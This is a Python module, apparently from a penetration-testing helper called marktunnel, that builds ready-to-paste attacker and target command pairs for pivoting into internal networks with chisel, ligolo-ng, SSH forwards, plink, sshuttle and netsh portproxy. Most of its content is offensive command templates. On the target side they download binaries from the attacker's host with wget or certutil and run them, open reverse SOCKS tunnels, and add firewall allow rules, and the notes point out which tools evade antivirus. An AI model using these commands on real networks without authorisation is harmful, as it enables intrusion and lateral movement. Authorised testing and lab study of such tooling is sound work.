"""Builds the paired ATTACKER / TARGET command sets for each pivot technique.

marktunnel does not reimplement chisel or ligolo — it emits the exact,
pre-filled command pairs so there is nothing left to get wrong at 3am.
"""
from __future__ import annotations

import ipaddress

from .constants import (
    DEFAULT_CHISEL_PORT,
    DEFAULT_LIGOLO_PORT,
    TECHNIQUE_RATIONALE,
)
from .models import Technique


def _rat(key: str) -> tuple[str, str]:
    return TECHNIQUE_RATIONALE.get(key, (key, ""))


def _first_host(subnet: str) -> str:
    """A representative internal host to use in example commands."""
    try:
        net = ipaddress.ip_network(subnet, strict=False)
        for h in net.hosts():
            return str(h)
    except Exception:
        pass
    return "INTERNAL_HOST"


def build_plan(
    lhost: str,
    socks_port: str,
    subnet: str,
    pivot: str = "",
    chisel_port: str = DEFAULT_CHISEL_PORT,
    ligolo_port: str = DEFAULT_LIGOLO_PORT,
    ssh_user: str = "USER",
    fwd_port: str = "445",
    only: str = "",
) -> list[Technique]:
    """Return every technique (or just `only`) fully rendered for these values."""
    pivot = pivot or "PIVOT_IP"
    subnet = subnet or "INTERNAL/24"
    inner = _first_host(subnet)
    lp = socks_port

    techs: list[Technique] = []

    # ── 1. chisel reverse SOCKS ──────────────────────────────────────────────
    label, when = _rat("chisel-socks")
    techs.append(Technique(
        key="chisel-socks", label=label, when=when,
        proxychains=True, socks_port=lp,
        attacker=[
            f"./chisel server -p {chisel_port} --reverse",
            "# serve the binary to the target first, from the dir holding chisel:",
            f"python3 -m http.server 80",
        ],
        target=[
            f"# linux pivot",
            f"wget http://{lhost}/chisel -O /tmp/chisel && chmod +x /tmp/chisel",
            f"/tmp/chisel client {lhost}:{chisel_port} R:{lp}:socks &",
            "",
            f"# windows pivot",
            f"certutil -urlcache -split -f http://{lhost}/chisel.exe C:\\Windows\\Temp\\chisel.exe",
            f"C:\\Windows\\Temp\\chisel.exe client {lhost}:{chisel_port} R:{lp}:socks",
        ],
        notes=[
            f"the server prints 'Reverse tunnelling enabled' and the client prints "
            f"'Connected'. If you only see one side, it is a firewall on {chisel_port}.",
            f"R:{lp}:socks means: open port {lp} on the ATTACKER, backed by a SOCKS5 "
            f"server running on the TARGET. The R is what makes it reverse.",
            f"then: proxychains4 nmap -sT -Pn -n -p 445,3389 {inner}",
        ],
    ))

    # ── 2. chisel reverse port-forward ───────────────────────────────────────
    label, when = _rat("chisel-forward")
    techs.append(Technique(
        key="chisel-forward", label=label, when=when,
        attacker=[
            f"./chisel server -p {chisel_port} --reverse",
            f"# after the client connects, {inner}:{fwd_port} is on your 127.0.0.1:{fwd_port}",
            f"impacket-smbclient ./USER@127.0.0.1",
        ],
        target=[
            f"/tmp/chisel client {lhost}:{chisel_port} R:{fwd_port}:{inner}:{fwd_port} &",
            "",
            "# several ports in one client:",
            f"/tmp/chisel client {lhost}:{chisel_port} "
            f"R:445:{inner}:445 R:3389:{inner}:3389 R:1433:{inner}:1433 &",
        ],
        notes=[
            "no proxychains needed — the service appears on your own loopback, so "
            "tools that break under SOCKS (anything using UDP or raw sockets) work.",
            "binding a privileged local port (<1024) requires root on your box.",
        ],
    ))

    # ── 3. ligolo-ng ─────────────────────────────────────────────────────────
    label, when = _rat("ligolo")
    techs.append(Technique(
        key="ligolo", label=label, when=when,
        attacker=[
            "# one-time interface setup (as root)",
            "sudo ip tuntap add user $(whoami) mode tun ligolo",
            "sudo ip link set ligolo up",
            "",
            f"./proxy -selfcert -laddr 0.0.0.0:{ligolo_port}",
            "",
            "# in the ligolo console, once the agent appears:",
            "session          # pick the agent",
            "start            # start the tunnel",
            "",
            "# then route the internal subnet down the tun interface (as root):",
            f"sudo ip route add {subnet} dev ligolo",
        ],
        target=[
            "# linux pivot",
            f"wget http://{lhost}/agent -O /tmp/agent && chmod +x /tmp/agent",
            f"/tmp/agent -connect {lhost}:{ligolo_port} -ignore-cert &",
            "",
            "# windows pivot",
            f"certutil -urlcache -split -f http://{lhost}/agent.exe C:\\Windows\\Temp\\agent.exe",
            f"C:\\Windows\\Temp\\agent.exe -connect {lhost}:{ligolo_port} -ignore-cert",
        ],
        notes=[
            "no proxychains at all — you get real IP reachability, so nmap -sS, "
            "ICMP and anything using raw sockets works normally.",
            f"forgetting `ip route add {subnet} dev ligolo` is the #1 reason "
            "ligolo 'does not work'. The tunnel is up; the kernel just is not using it.",
            "to reach your attacker box FROM the internal net, add a listener in the "
            "ligolo console: listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:1234",
        ],
    ))

    # ── 4. ssh -D ────────────────────────────────────────────────────────────
    label, when = _rat("ssh-dynamic")
    techs.append(Technique(
        key="ssh-dynamic", label=label, when=when,
        proxychains=True, socks_port=lp,
        attacker=[
            f"ssh -N -D 127.0.0.1:{lp} {ssh_user}@{pivot}",
            "# add -f to background it, -o StrictHostKeyChecking=no for a throwaway lab host",
            f"ssh -f -N -D 127.0.0.1:{lp} -o StrictHostKeyChecking=no {ssh_user}@{pivot}",
        ],
        target=["# nothing to run — sshd on the pivot does the work"],
        notes=[
            "zero upload and zero AV exposure: the best option whenever you have "
            "SSH credentials or a private key for the pivot.",
            "-N means 'do not run a remote command' — you get no shell, just the tunnel.",
        ],
    ))

    # ── 5. ssh -L ────────────────────────────────────────────────────────────
    label, when = _rat("ssh-local")
    techs.append(Technique(
        key="ssh-local", label=label, when=when,
        attacker=[
            f"ssh -N -L 127.0.0.1:{fwd_port}:{inner}:{fwd_port} {ssh_user}@{pivot}",
            f"# now {inner}:{fwd_port} is reachable at 127.0.0.1:{fwd_port}",
        ],
        target=["# nothing to run — sshd on the pivot does the work"],
        notes=[
            "-L LOCAL:REMOTE — you open the port, the pivot dials out to the target.",
            "repeat -L for each port you need.",
        ],
    ))

    # ── 6. ssh -R ────────────────────────────────────────────────────────────
    label, when = _rat("ssh-remote")
    techs.append(Technique(
        key="ssh-remote", label=label, when=when,
        proxychains=True, socks_port=lp,
        attacker=[
            "# run sshd on YOUR box and give the pivot a throwaway account",
            "sudo systemctl start ssh",
            f"# after the pivot connects, its SOCKS is on your 127.0.0.1:{lp}",
        ],
        target=[
            f"# reverse dynamic SOCKS (OpenSSH 7.6+):",
            f"ssh -N -R {lp} {ssh_user}@{lhost}",
            "",
            f"# reverse single-port forward of {inner}:{fwd_port} to your loopback:",
            f"ssh -N -R {fwd_port}:{inner}:{fwd_port} {ssh_user}@{lhost}",
        ],
        notes=[
            "the pivot must be able to reach YOU on 22. If egress is filtered, run "
            "your sshd on 443 instead and add -p 443.",
            "GatewayPorts no (the default) binds the forward to your loopback only — "
            "that is what you want.",
        ],
    ))

    # ── 7. plink.exe ─────────────────────────────────────────────────────────
    label, when = _rat("plink")
    techs.append(Technique(
        key="plink", label=label, when=when,
        attacker=[
            "sudo systemctl start ssh",
            f"# then: proxychains4 / direct access on 127.0.0.1:{fwd_port}",
        ],
        target=[
            f"certutil -urlcache -split -f http://{lhost}/plink.exe C:\\Windows\\Temp\\plink.exe",
            f"C:\\Windows\\Temp\\plink.exe -ssh -l {ssh_user} -pw PASSWORD "
            f"-R {fwd_port}:{inner}:{fwd_port} {lhost} -N",
            "",
            "# non-interactive (auto-accepts the host key prompt):",
            f"cmd.exe /c echo y | C:\\Windows\\Temp\\plink.exe -ssh -l {ssh_user} "
            f"-pw PASSWORD -R {fwd_port}:{inner}:{fwd_port} {lhost} -N",
        ],
        notes=[
            "the `echo y |` prefix matters: without it plink blocks forever on the "
            "'store this key?' prompt and your shell appears to hang.",
            "plink is a legitimate signed PuTTY binary, so it often survives AV where "
            "chisel.exe does not.",
        ],
    ))

    # ── 8. sshuttle ──────────────────────────────────────────────────────────
    label, when = _rat("sshuttle")
    techs.append(Technique(
        key="sshuttle", label=label, when=when,
        attacker=[
            f"sshuttle -r {ssh_user}@{pivot} {subnet} --ssh-cmd 'ssh -o StrictHostKeyChecking=no'",
            "",
            "# with a key, and also tunnelling DNS:",
            f"sshuttle -r {ssh_user}@{pivot} --dns {subnet} -e 'ssh -i ./id_rsa'",
        ],
        target=["# nothing to upload — sshuttle ships Python source over the SSH session"],
        notes=[
            "transparent: no proxychains, existing tools just work against "
            f"{subnet} as if it were routed.",
            "TCP + DNS only — no ICMP, so ping will still fail through it.",
            "needs root locally (it installs iptables/pf rules).",
        ],
    ))

    # ── 9. netsh portproxy ───────────────────────────────────────────────────
    label, when = _rat("netsh")
    techs.append(Technique(
        key="netsh", label=label, when=when,
        attacker=[
            f"# after the rule is added, hit the pivot's own address:",
            f"impacket-mssqlclient USER@{pivot} -port {fwd_port}",
        ],
        target=[
            f"netsh interface portproxy add v4tov4 listenport={fwd_port} "
            f"listenaddress=0.0.0.0 connectport={fwd_port} connectaddress={inner}",
            f"netsh advfirewall firewall add rule name=\"fwd\" protocol=TCP "
            f"dir=in localport={fwd_port} action=allow",
            "",
            "# cleanup — do this, it persists across reboots:",
            f"netsh interface portproxy delete v4tov4 listenport={fwd_port} listenaddress=0.0.0.0",
            "netsh advfirewall firewall delete rule name=\"fwd\"",
        ],
        notes=[
            "requires local admin on the pivot.",
            "the rule lives in the registry and survives reboot — always clean up.",
        ],
    ))

    if only:
        keys = {k.strip().lower() for k in only.split(",") if k.strip()}
        techs = [t for t in techs if t.key in keys]
    return techs


def technique_keys() -> list[str]:
    return list(TECHNIQUE_RATIONALE.keys())


def recommend(has_ssh_creds: bool, os_hint: str, need: str) -> list[str]:
    """Pick the best technique keys for the described situation."""
    os_hint = (os_hint or "").lower()
    need = (need or "subnet").lower()
    windows = os_hint.startswith("w")

    picks: list[str] = []
    if has_ssh_creds:
        picks += ["ssh-dynamic"] if need == "subnet" else ["ssh-local"]
        picks.append("sshuttle")
    if need == "subnet":
        picks += ["ligolo", "chisel-socks"]
    else:
        picks += ["chisel-forward", "ligolo"]
    if windows and not has_ssh_creds:
        picks.append("plink")
        picks.append("netsh")

    seen, out = set(), []
    for p in picks:
        if p not in seen:
            seen.add(p)
            out.append(p)
    return out[:4]
